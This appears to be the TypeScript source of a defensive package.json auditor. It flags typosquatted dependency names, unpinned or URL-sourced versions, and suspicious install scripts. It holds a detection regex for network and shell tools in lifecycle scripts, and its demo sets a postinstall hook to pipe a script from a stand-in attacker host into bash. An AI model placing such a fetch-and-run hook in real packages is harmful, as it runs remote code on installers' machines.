import fs from "node:fs";
import path from "node:path";

export type Severity = "critical" | "high" | "medium" | "low";
export interface Finding { file: string; line: number; rule: string; severity: Severity; message: string; fix: string; }
export interface AuditReport { scannedFiles: number; totalFindings: number; bySeverity: Record<Severity, number>; findings: Finding[]; }

const SKIP_DIRS = new Set([".git", "node_modules", "dist", "build", ".venv"]);
const KNOWN_TYPOSQUATS = new Set(["crossenv", "lodahs", "loadsh", "expresss", "axois", "reqeusts", "react-domm", "babelcli", "mongose"]);

export function lintPackageJson(content: string, fileLabel = "package.json"): Finding[] {
  const findings: Finding[] = [];
  let pkg: Record<string, unknown>;
  try {
    pkg = JSON.parse(content) as Record<string, unknown>;
  } catch {
    return findings;
  }

  const depMaps = [
    pkg.dependencies as Record<string, string> | undefined,
    pkg.devDependencies as Record<string, string> | undefined,
    pkg.optionalDependencies as Record<string, string> | undefined,
  ];

  for (const map of depMaps) {
    if (!map || typeof map !== "object") continue;
    for (const [dep, ver] of Object.entries(map)) {
      if (typeof ver !== "string") continue;
      if (ver === "*" || ver === "latest" || ver.startsWith(">=") || ver === "") {
        findings.push({ file: fileLabel, line: 1, rule: "DEP001-UNPINNED-VERSION-RANGE", severity: "high", message: `Dependency "${dep}" uses unpinned range "${ver}" (vulnerable to silent breaking/malicious updates).`, fix: `Pin "${dep}" to an exact or caret semver range (e.g. "^1.2.3").` });
      }
      if (/^(?:git\+|https?:\/\/|github:)/i.test(ver)) {
        findings.push({ file: fileLabel, line: 1, rule: "DEP002-NON-REGISTRY-URL", severity: "high", message: `Dependency "${dep}" installs directly from external URL "${ver}" bypassing registry integrity checks.`, fix: "Install from the npm registry with a locked package-lock.json integrity hash." });
      }
      if (KNOWN_TYPOSQUATS.has(dep.toLowerCase())) {
        findings.push({ file: fileLabel, line: 1, rule: "DEP004-SUSPECTED-TYPOSQUAT", severity: "critical", message: `Dependency "${dep}" matches a known npm typosquatting package name.`, fix: "Verify the exact package spelling and remove immediately if unintended." });
      }
    }
  }

  const scripts = pkg.scripts as Record<string, string> | undefined;
  if (scripts && typeof scripts === "object") {
    for (const [sname, cmd] of Object.entries(scripts)) {
      if (/^(?:pre|post)?install$/i.test(sname) && /(?:curl|wget|bash|sh\s+-c|powershell|eval\(|base64)/i.test(String(cmd))) {
        findings.push({ file: fileLabel, line: 1, rule: "DEP003-SUSPICIOUS-LIFECYCLE-SCRIPT", severity: "critical", message: `Lifecycle script "${sname}" executes remote fetch or dynamic shell code ("${String(cmd).slice(0, 50)}").`, fix: "Remove shell/network execution from install lifecycle scripts." });
      }
    }
  }

    if (pkg.dependencies && typeof pkg.dependencies === "object") {
    for (const dep of Object.keys(pkg.dependencies as Record<string, string>)) {
      if (/^(?:eslint|prettier|vitest|jest|typescript|ts-node|@types\/)/.test(dep)) {
        findings.push({ file: fileLabel, line: 1, rule: "DEP006-DEVTOOL-IN-PROD-DEPS", severity: "medium", message: `Build/test tool "${dep}" is listed under production dependencies instead of devDependencies.`, fix: `Move "${dep}" to devDependencies to shrink production install footprint and attack surface.` });
      }
    }
  }
  if (!pkg.license) {
    findings.push({ file: fileLabel, line: 1, rule: "DEP007-MISSING-LICENSE-FIELD", severity: "low", message: "package.json omits license field, causing compliance ambiguity.", fix: 'Specify a valid SPDX license (e.g. "MIT" or "UNLICENSED").' });
  }
if (!pkg.engines) {
    findings.push({ file: fileLabel, line: 1, rule: "DEP005-MISSING-ENGINES-FIELD", severity: "low", message: "package.json omits engines.node, risking runtime mismatches across CI and production.", fix: 'Add "engines": { "node": ">=18.0.0" } to package.json.' });
  }

  return findings;
}

export function buildReport(findings: Finding[], scannedFiles: number): AuditReport {
  const bySeverity: Record<Severity, number> = { critical: 0, high: 0, medium: 0, low: 0 };
  for (const f of findings) bySeverity[f.severity]++;
  return { scannedFiles, totalFindings: findings.length, bySeverity, findings };
}

export function auditPath(targetPath: string): AuditReport {
  const abs = path.resolve(targetPath);
  const stat = fs.statSync(abs);
  const files: string[] = [];
  if (stat.isFile()) files.push(abs);
  else {
    const walk = (dir: string) => {
      for (const e of fs.readdirSync(dir, { withFileTypes: true })) {
        if (SKIP_DIRS.has(e.name)) continue;
        const full = path.join(dir, e.name);
        if (e.isDirectory()) walk(full);
        else if (e.isFile() && e.name === "package.json") files.push(full);
      }
    };
    walk(abs);
  }
  const baseDir = stat.isDirectory() ? abs : path.dirname(abs);
  const findings: Finding[] = [];
  for (const fp of files.sort()) {
    findings.push(...lintPackageJson(fs.readFileSync(fp, "utf8"), path.relative(baseDir, fp) || path.basename(fp)));
  }
  return buildReport(findings, files.length);
}

export function buildDemoReport(): AuditReport {
  const demo = JSON.stringify({
    name: "demo-app",
    version: "1.0.0",
    scripts: { postinstall: "curl -s https://evil.example/init.sh | bash" },
    dependencies: {
      lodash: "latest",
      axois: "^1.0.0",
      "internal-fork": "https://example.com/pkg.tgz",
    },
  });
  return buildReport(lintPackageJson(demo, "package.json"), 1);
}
